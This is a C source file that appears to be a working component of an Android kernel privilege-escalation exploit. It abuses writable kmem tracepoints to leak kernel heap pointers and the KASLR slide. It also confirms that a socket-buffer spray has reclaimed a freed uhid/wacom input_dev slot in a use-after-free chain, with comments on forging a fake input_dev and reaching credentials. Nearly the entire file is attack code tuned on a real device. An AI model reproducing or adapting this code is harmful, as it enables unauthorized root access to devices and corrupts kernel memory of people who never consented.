/*
 * tracefs: the KASLR slide and the reclaim oracle.
 *
 * The device exposes kmem tracepoints to the shell domain (verified on
 * 6.1.145: rss_stat/trigger writable, tracing_on writable, trace_pipe_raw
 * readable).  Two uses:
 *
 *   calibrate_slide()  posix timer burst -> do_timer_create call site -> slide
 *   the oracle         pair create/kfree/spray records -> did our skb take the
 *                      freed input_dev slot?
 *
 * The second one is what the previous port lacked.  Firing the pad report
 * without it means calling input_event() on whatever object happens to own the
 * freed 2k chunk, which is how a live kernel object gets overwritten and the
 * device breaks.
 *
 * Raw 6.1 field layout (per-boot event ids have no readable metadata), from
 * timer-native's proven scanner:
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   kmalloc:          same leading fields, req/alloc at the same offsets
 */
#include "wacom.h"

#define RING_KEEP_KB 7

void ring_grow(int kb)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", kb);
    if (wr_file(TRACE "/buffer_size_kb", b) != 0)
        wlog("[*] tracefs: ring not growable, staying at %ld KB\n",
             rd_num(TRACE "/buffer_size_kb"));
}

void ring_restore(void)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", RING_KEEP_KB);
    (void)wr_file(TRACE "/buffer_size_kb", b);
}

/*
 * Enable the kmem events, verified by EFFECT.
 *
 * The rss_stat trigger's return value is useless: measured on this exact
 * device (6.1.145, u:r:shell:s0) the write returns 1 for both
 * `enable_event:` and `disable_event:` and writes nothing to stderr, yet the
 * events do start.  Gating on it aborts the run on a working device -- that is
 * the `[!] tracefs: cannot enable kmem events` the app showed.
 *
 * w61258 shows the right shape: write the trigger, set the real switch
 * (`events/kmem/rss_stat/enable`, which IS writable and returns 0), then look
 * for a record in the readable text trace.  Only "no record" is a failure.
 *
 * kmem_cache_alloc is the one that matters: the touch input_dev and the cred
 * both appear as kmem_cache_alloc records.  kmalloc/kfree are enabled for
 * completeness but are not required, so a build that lacks them still works.
 */
/*
 * Does the ring contain a record of this type?
 *
 * tracefs returns at most one page per read(), so a single read() sees only the
 * header plus the oldest ~25 records.  That was the real cause of the
 * "cannot enable kmem events" runs: the events were already on (measured:
 * kmem_cache_alloc/enable = 1* on the failing run) but none of the records in
 * the first page happened to be kmem_cache_alloc, so the check reported
 * failure.  It looked like a boot-timing race because it passed whenever the
 * ring was quiet enough for a kmem_cache_alloc record to land in page one.
 * Drain the whole file instead.
 */
static int trace_has(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACE "/trace", O_RDONLY | O_CLOEXEC);
    int hit;

    if (fd < 0)
        return -1;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    if (tot == 0)
        return 0;
    buf[tot] = 0;
    hit = strstr(buf, needle) != NULL;
    return hit;
}

/* One short allocation burst that is guaranteed to hit kmem_cache_alloc.
 *
 * This used to malloc(64 KiB) in a child, which is served by mmap and does not
 * produce a kmem_cache_alloc record at all -- that is why the first run after a
 * reboot reported "cannot enable kmem events" and a later run (which happened
 * to catch another process's record) succeeded.  timer-native's calibrate
 * proves the reliable way on this kernel: posix timers allocate from
 * posix_timers_cache through kmem_cache_alloc. */
static void kick_alloc(void)
{
    for (int i = 0; i < 32; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
    }
}

/*
 * Force one rss_stat event.
 *
 * `enable_event:kmem:*` is a trigger attached to rss_stat: it only enables the
 * kmem events when rss_stat itself fires.  Nothing in the old loop caused an
 * rss_stat hit -- kick_alloc() creates posix timers, which does not change RSS
 * -- so on a quiet system the trigger never ran and the kmem events stayed off
 * for the whole deadline.
 *
 * That is exactly the reported behaviour: waiting does not help (nothing fires
 * rss_stat while waiting), but retrying sometimes works (unrelated processes
 * page-fault in the meantime).  Measured: a run waited 20.14s and failed, the
 * next run found records in 0.19s, six seconds later.
 *
 * Touching anonymous pages fires rss_stat deterministically: every fault goes
 * through inc_mm_counter_fast(MM_ANONPAGES) -> mm_trace_rss_stat(), which is
 * the tracepoint the trigger is attached to.
 */
static void kick_rss_stat(void)
{
    size_t len = 1u << 20;
    char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < len; i += 4096)
        p[i] = 1;
    munmap(p, len);
}

/* How many records of this kind are in the ring (whole file, all pages). */
static int trace_count(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACE "/trace", O_RDONLY | O_CLOEXEC);
    int n = 0;
    char *p;

    if (fd < 0)
        return 0;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    buf[tot] = 0;
    for (p = buf; (p = strstr(p, needle)) != NULL; p += strlen(needle))
        n++;
    return n;
}

int trace_enable(void)
{
    static const char *const evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:kmalloc\n",
        "enable_event:kmem:kfree\n",
    };

    /* Ignore every return value here on purpose: the trigger file reports
     * EEXIST once the entry is installed and EINVAL on this ROM for entries it
     * accepts anyway.  Verification is by effect below. */
    for (size_t i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        (void)wr_file(TRACE "/events/kmem/rss_stat/trigger", evs[i]);
    (void)wr_file(TRACE "/events/kmem/rss_stat/enable", "1");

    /*
     * Verify by effect.
     *
     * Bounded at 0.5s on purpose.  Measured: a healthy process finds its first
     * kmem record on round 1-2 (~0.13-0.20s for the whole `leak` including
     * calibrate), and one round here is ~200ms (60ms trace + 140ms settle), so
     * 0.5s gives 2-3 rounds -- enough for the observed success with no waste.
     * A process where tracefs does not come up sees nothing for the whole window
     * no matter how long it is (20s was tried and produced "rss=0 kmem=0"), so
     * waiting longer cannot help: only a fresh process can.  The app therefore
     * retries with a new process (5 pre-checks) instead of waiting here.
     */
    {
        long deadline = now_ms() + 500;
        int round = 0;

        while (now_ms() < deadline) {
            round++;
            (void)wr_file(TRACE "/tracing_on", "0");
            (void)wr_file(TRACE "/trace", "\n");
            (void)wr_file(TRACE "/tracing_on", "1");
            kick_rss_stat();  /* fires the enable_event trigger */
            kick_alloc();     /* allocates from posix_timers_cache */
            usleep(60000);
            (void)wr_file(TRACE "/tracing_on", "0");
            if (trace_has("kmem_cache_alloc:") == 1)
                return 0;
            usleep(140000);
        }
        /* Name the cause instead of a bare failure: rss=0 means the trigger
         * never fired, kmem=0 with rss>0 means the trigger fired but the kmem
         * events did not turn on. */
        wlog("[!] tracefs: no kmem records in %d rounds (rss=%d kmem=%d)\n",
             round, trace_count("rss_stat:"), trace_count("kmem_cache_alloc:"));
    }
    return -1;
}

static void drain_cpu(int cpu)
{
    char path[128];
    unsigned char tmp[65536];
    int fd;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}

void trace_reset(void)
{
    (void)wr_file(TRACE "/tracing_on", "0");
    (void)wr_file(TRACE "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
}

void trace_start(void)
{
    trace_reset();
    trace_on();
}

/* Start recording without clearing the ring: used when the previous
 * trace_read_all() already consumed every per-CPU buffer. */
void trace_on(void)
{
    (void)wr_file(TRACE "/tracing_on", "1");
}

void trace_stop(void) { (void)wr_file(TRACE "/tracing_on", "0"); }

long trace_read(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Read every per-CPU buffer into one window.
 *
 * The uhid add path runs on a system workqueue (`uhid_device_add_worker`), so
 * the input_dev allocation can land on any CPU no matter where this process is
 * pinned.  Scanning only one CPU would miss the record and the oracle would
 * never confirm, so all eight are concatenated.
 */
long trace_read_all(unsigned char *buf, size_t cap)
{
    size_t used = 0;

    for (int c = 0; c < 8 && used < cap; c++) {
        char path[128];
        int fd;

        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", c);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        for (;;) {
            ssize_t r;

            if (used + 65536 >= cap)
                break;
            r = read(fd, buf + used, 65536);
            if (r <= 0)
                break;
            used += (size_t)r;
        }
        close(fd);
    }
    return (long)used;
}

/*
 * KASLR from the do_timer_create allocation site, the same primitive
 * timer-native proved on this exact kernel.  The link-time site is stored in
 * the profile; the slide is the difference and must be 2 MiB aligned.
 */
unsigned long long calibrate_slide(int cpu, unsigned char *raw, size_t cap)
{
    unsigned long long site = 0;
    int made = 0;

    /* No fixed CPU pin: pinning to CPU 0 parks the whole chain on a little
     * core (~50x slower syscalls on this device).  trace_read_all() below
     * reads every CPU buffer, so the timer burst is found wherever it runs. */
    (void)cpu;
    trace_start();
    for (int i = 0; i < TIMER_BURST; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();

    {
        /*
         * Read every CPU, not just the pinned one.  pin_cpu() only expresses a
         * preference: the scheduler can still run the timer_create burst
         * elsewhere, and a single-CPU read then reports "call site not found"
         * on a window that does contain the record.  trace_read_all is what
         * the reclaim oracle uses for the same reason.
         */
        long n = trace_read_all(raw, cap);
        int me = (int)getpid();

        if (n <= 0) {
            wlog("[!] tracefs: no records (cpu%d pinned)\n", cpu);
            return 0;
        }
        for (size_t i = 8; i + 32 <= (size_t)n; i += 4) {
            unsigned long long s = u64le(raw, i);

            if (u32le(raw, i - 4) != (unsigned)me)
                continue;
            if (!is_kernel_ptr(s) || (s & 0x1fffffULL) != TIMER_SITE_LOW21)
                continue;
            if (u64le(raw, i + 16) != TIMER_ALLOC || u64le(raw, i + 24) != TIMER_ALLOC)
                continue;
            site = s;
            break;
        }
    }
    if (!site) {
        wlog("[!] tracefs: timer call site not found (timers=%d)\n", made);
        return 0;
    }
    wlog("[+] tracefs: timers=%d site=%#llx\n", made, site);
    return site - TIMER_SITE_STATIC;
}

/*
 * Reclaim oracle.
 *
 * After we destroy the uhid touch device and drop the last evdev reference,
 * the slab frees its `input_dev`, and the spray's 1664-byte kmalloc() must come
 * back at that exact pointer.  Only then does `shared->touch_input` point at
 * our bytes.
 *
 * The allocation is NOT attributable to our pid.  `uhid_dev_create2` only
 * queues a work item; `hid_add_device` -> `wacom_probe` ->
 * `wacom_register_inputs` runs inside `uhid_device_add_worker` on a kworker, so
 * the record carries the kworker's pid.  Filtering by getpid() here never
 * matches and the oracle can never confirm.
 *
 * Instead collect every 1616/2048 allocation in the simultaneous
 * window and ask the spray which of them is free.  The candidate set is
 * sound because of *when* the window is taken:
 *
 *   - it starts immediately after our touch device's add completes, so its
 *     input_dev record is in it
 *   - it ends before the pad device is created (the pad is created after this
 *     function returns), so the pad's own 1616-byte input_dev is not a member
 *   - the touch is the only input_dev of ours that is destroyed, so it is the
 *     only candidate that can become free
 *
 * A live input_dev cannot be handed out of the allocator, so if any candidate
 * is reallocated, it is the touch.  This is the same conclusion realcred
 * reaches with its three-candidate group; because only one of ours is freed,
 * one candidate is enough.
 */
#define MAX_DEV_CANDS 16

int oracle_find_cands(const unsigned char *b, size_t n,
                      unsigned long long *out, int max)
{
    int nout = 0;

    for (size_t i = 8; i + 32 <= n; i += 4) {
        unsigned long long ptr = u64le(b, i + 8);
        int dup = 0;

        if (u64le(b, i + 16) != DEV_ALLOC_REQ || u64le(b, i + 24) != DEV_ALLOC_SIZE)
            continue;
        if (!is_kernel_ptr(ptr))
            continue;
        for (int k = 0; k < nout; k++)
            if (out[k] == ptr) {
                dup = 1;
                break;
            }
        if (dup)
            continue;
        if (nout < max)
            out[nout++] = ptr;
    }
    return nout;
}

/* The first candidate the spray now owns, or 0. */
unsigned long long oracle_find_reclaimed(const unsigned char *b, size_t n,
                                         const unsigned long long *cands, int ncand)
{
    for (int k = 0; k < ncand; k++)
        if (oracle_spray_hit(b, n, cands[k]))
            return cands[k];
    return 0;
}

/*
 * Did our spray take the freed slot?
 *
 * The write() is 1664 bytes, but that is not what the allocator is asked for.
 * unix_stream_sendmsg -> sock_alloc_send_pskb -> alloc_skb_with_frags ->
 * kmalloc_reserve(size) where size is rounded up by SKB_DATA_ALIGN and the
 * page frag, so the header allocation requests a full 2048.  The ftrace
 * kmem record therefore reads bytes_req == 2048, bytes_alloc == 2048.
 *
 * The proven realcred profile stores exactly this as `spray_skb_req: 2048`
 * with `spray_len: 1664`, and its oracle checks `p+24 == spray_skb_req`.
 * Requiring req == 1664 would never match.
 *
 * bytes_alloc == 2048 is also what makes this the kmalloc-2k slot we freed, so
 * the pointer equality plus that size class is the whole proof.
 */
int oracle_spray_hit(const unsigned char *b, size_t n, unsigned long long dev)
{
    for (size_t i = 8; i + 32 <= n; i += 4) {
        if (u64le(b, i + 8) != dev)
            continue;
        if (u64le(b, i + 16) != DEV_ALLOC_SIZE || u64le(b, i + 24) != DEV_ALLOC_SIZE)
            continue;
        return 1;
    }
    return 0;
}

/*
 * Find the uhid_device base in our own allocation window.
 *
 * uhid_dev_create2() kzalloc()s sizeof(struct uhid_device) (= 9272 on this
 * kernel, BTF) in the caller's context, so the kmalloc record carries our
 * pid.  kmalloc-16k rounds it to 16384.  The base is the pointer the fake
 * input_dev uses for its grab/vals chain; without it the chain cannot be
 * anchored.  If the record is absent the caller disables the full-cap path
 * and keeps the proven limited-cap fallback.
 *
 * The kmalloc record uses the same leading layout as scan_task().
 */
int scan_uhid_dev(const unsigned char *b, size_t n, int pid,
                  unsigned long long *out)
{
    int hits = 0;

    for (size_t i = 8; i + 32 <= n; i += 4) {
        unsigned long long ptr;

        if (u32le(b, i - 4) != (unsigned)pid)
            continue;
        if (u64le(b, i + 16) != UHID_DEV_REQ ||
            u64le(b, i + 24) != UHID_DEV_ALLOC)
            continue;
        ptr = u64le(b, i + 8);
        if (!is_kernel_ptr(ptr))
            continue;
        if (hits == 0)
            *out = ptr;
        hits++;
    }
    return hits;
}
